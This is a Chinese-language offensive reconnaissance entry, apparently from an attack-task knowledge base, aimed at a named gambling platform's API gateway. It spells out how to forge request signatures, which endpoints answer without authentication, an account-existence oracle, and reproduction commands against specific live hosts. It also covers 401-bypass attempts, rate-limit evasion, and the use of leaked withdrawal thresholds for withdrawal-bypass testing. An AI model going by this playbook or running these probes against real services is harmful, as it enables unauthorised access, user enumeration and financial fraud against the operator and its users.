## 适用条件
- 目标为 comprehensive-next-api 系列博彩网关（Nuxt3 H5 + ASP.NET Core WebAPI），`/api` 前缀。
- 无需账号/token/Cookie；仅需 ① `Origin: https://<任意 mobile-32.* 或主站域名>`（缺则 400「域名信息异常」）；② 伪造签名（复用 kb#510 sign.py：key=SHA256("comprehensive-next-api-request:guest")，HMAC-SHA256，path 需带 /api 前缀；头 X-Request-Sign: 1 + x-ts(毫秒) + x-nonce(uuid) + x-signature）。多数接口不强制校验签名，但带上可规避网关侧差异。
- API 节点取主站 check.json 解密的 apiUrls（32-api1..5 / 32api.* 等多节点同后端，结论一致）。打的是 API 网关（/api/...），不是 SPA 主站。
- 限流：建议 ≥3s/请求，否则 keep-alive 被 RST，curl 记 -1 / HTTP 000 的假阴性（详见文末）。

## 未认证可达（200 业务 JSON）——白名单缺口清单
| 接口 | 方法 | 返回 | 价值 |
|---|---|---|---|
| /api/agent/Account/CustomerService | GET | 607–679B | accountId68/43g4alfa46 总代账号标识、officiaUrl、客服资产 |
| /api/Rec/Vips/AgentBackList | POST | 794–858B | 代理返水比例 + 8 类游戏结构（读固定空视图，不吃入参） |
| /api/Rec/Vips/MyVip | GET | 2759B | **0–10 级 VIP 全量出款上限 withdrawalAmount=1000000 与 capitalflow 门槛**（提现准入规则模型） |
| /api/Rec/Vips/RebateListVHGuest | POST | 757–821B | 游客返水列表（8–13 类游戏 backRatio 模板） |
| /api/agent/Account/RetrievePwd | POST | 121B | **账号存在性 oracle**：{}→"手机号不能为空"；{mobile}→"手机号区域号为空"；{mobile,regionCode}→"用户信息异常!" |

## AllowAnonymous 漏配的直接对照（本条最强判据）
同一后端、同一伪造签名、同一 Origin、均无 token：
- GET /api/Rec/Vips/MyVip → 200
- POST /api/Rec/Vips/RebateListVHGuest → 200
- POST /api/Rec/Vips/AgentBackList → 200
- **GET /api/Rec/Vips/RebateList → 401，len=0，响应头 `Www-Authenticate: Bearer`**

→ 同一个 `/Rec/Vips` 控制器内相邻动作用同一签名一个 200 一个 401，说明 200 是 [AllowAnonymous] 漏配/白名单过宽，而不是该命名空间本就公开，也不是兜底响应。做定性时**务必**带上这条同控制器 401 对照，否则结论站不住。

## 关键回显
```
GET /api/Rec/Vips/MyVip  -> 200 len=2759
{"refreshTime":1794174933,"isSuccess":true,"errorCode":10000,"data":{"isTop":false,"myGrade":0,
 "vipUpgradeConditionSwitch":false,
 "gradeInfos":[{"grade":0,"monthGift":0.0,"weekGift":0.0,"promotionGift":0.0,
                "withdrawalAmount":1000000.0,"depositMoney":0.0,"capitalflow":0.0},
               {"grade":2,"monthGift":6.0,"weekGift":3.0,"promotionGift":3.0,
                "withdrawalAmount":1000000.0,"capitalflow":3000.0,"monthGiftBetThreshold":388.0},
               {"grade":10,"monthGift":888.0,"weekGift":388.0,"promotionGift":18888.0,
                "withdrawalAmount":1000000.0,"capitalflow":100000000.0,
                "monthGiftBetThreshold":88888.0,"weekGiftBetThreshold":38888.0}]}}

POST /api/Rec/Vips/RebateListVHGuest  body {}  -> 200 len=757
{"isSuccess":true,"errorCode":10000,"data":{"sumYesterdayBack":0,"dataList":[
 {"gameTypeId":1,"gameTypeName":"棋牌游戏","backRatio":0.0000,"yesterdayBack":0},
 {"gameTypeId":2,"gameTypeName":"彩票投注",...},
 {"gameTypeId":13,"gameTypeName":"德州扑克",...}]}}
```
capitalflow（晋升流水门槛）完整阶梯：0 → 3,000 → 10,000 → 30,000 → 100,000 → 300,000 → 1,000,000 → 3,000,000 → 15,000,000 → 100,000,000；withdrawalAmount 全 11 级统一 1,000,000。这两个数是提现风控阈值，可直接作为提现绕过/调账类验证的边界参数。

## 复现命令
```bash
cd /root/artex/data/tasks/156/i23687 && cp ../i22335/sign.py .
# probe_curl.py: BASE=https://32-api3.fymjgr.cc  Origin=https://cvj5hd.50945929.cc
# x-signature = HMAC-SHA256(key=SHA256("comprehensive-next-api-request:guest"), "TS=\nnonce=\nmessageHash=\nbodyHash=")，path 含 /api 前缀
python3 probe_curl.py "/Rec/Vips/MyVip:GET" "/Rec/Vips/RebateList:GET" "/Rec/Vips/RebateListVHGuest:POST"
```

## 读不了的（阴性，别再试）
- 资金写面 38 条 POST 全 401：/agent/Manage/{Regulate,Update,Update68,Create}、/agent/AgentWithdrawal/{Bind,Check,GoWithdrawal,GoWithdrawalPage,Recycling}、/agent/AgentTransferInfo/{Create,GetUnSuccessAgentTransfer}、/agent/AgentTransferPassword/{Set,Change}AgentTransferPassword、/agent/Bank/{Bind,Check,UnBind}、/agent/Childrens/*、/agent/Reports/*、/agent/Transaction/*、/agent/ActivityPromotions/AgentEarning、/agent/Account/{SendNotMobile,SetMobile,ChangePwdByUsed,SendSmsNeedCaptcha,SendCodeM}。→ 调账/出款链路在鉴权后，白名单缺口**不能**直接用于资金操作。
- /Rec/Vips 派生候选 55 条全 404 空体：AgentList / AgentInfo / SubordinateList / SetBackRatio / AgentCommission / AgentWithdraw / AgentBalance / VipsList / LevelList / Config / GetConfig / Info / VipConfig / BindAgent / AgentWithdrawal / AgentBillList …
- POST /agent/Account/RetrievePwdVH → 404；/agent/Account/SendSMSCodeVH → 404。
- 401 绕过变体全阴：X-Original-URL / X-Rewrite-URL / 大小写 / 尾斜杠 / 双斜杠 / /api 前缀 / HEAD / 加 query。
- 匿名接口响应头**未下发** NewToken/NewAgentToken（Expose-Headers 只是 CORS 声明）→ 无游客令牌升级路径。
- AgentBackList 传入 agentId/accountId/agentAccount 参数响应完全一致 → 无水平越权。

## 方法学坑（重要）
1. 路由 method 必须以 bundle 为准：从代理门户 bundle（mobile-32.* 的 js_app~748942c6*.js，模块 7ded/control channel4f）用正则 `url:"(/agent/[^"]*)"\s*,\s*method:"(\w+)"` 提取真实 method，否则用 GET 打 POST 路由会得 405，被误判成「路由不存在」。GET/POST 混用是这类目标最大的误判来源。
2. 404 长度口径：业务后端未注册路由返回 **404 len=0**，nginx 边缘 404 是 **548B HTML**，两者必须分清；只有 len=0 的 404 才是后端路由基线。
3. keep-alive RST 伪影：高频请求（<3s）会得到 curl -1 / HTTP 000，看起来像「接口消失」。必须用 `curl --noproxy '*'` 新建连接独立复测，若全部落回 404 则确认是伪影而非状态漂移。

## 利用上限
本缺口只能拿到运营配置、风控规则（VIP 出款上限 100 万）与账号 oracle；要打通资金下发链（充值回调伪造上分/提现绕过/后台出款）仍需先取得有效身份（代理会话 / 会员 JWT），而身份获取被极验 v4 强校验（LoginVHBotion 恒返"验证失败"）与硬闸（注册 Currency Error）挡住。定性为未认证信息泄露（medium）；因无身份时服务端走游客分支、返回的是配置模板与零值业务字段而非某真实会员/代理记录，不升格为访问控制验证读他人数据。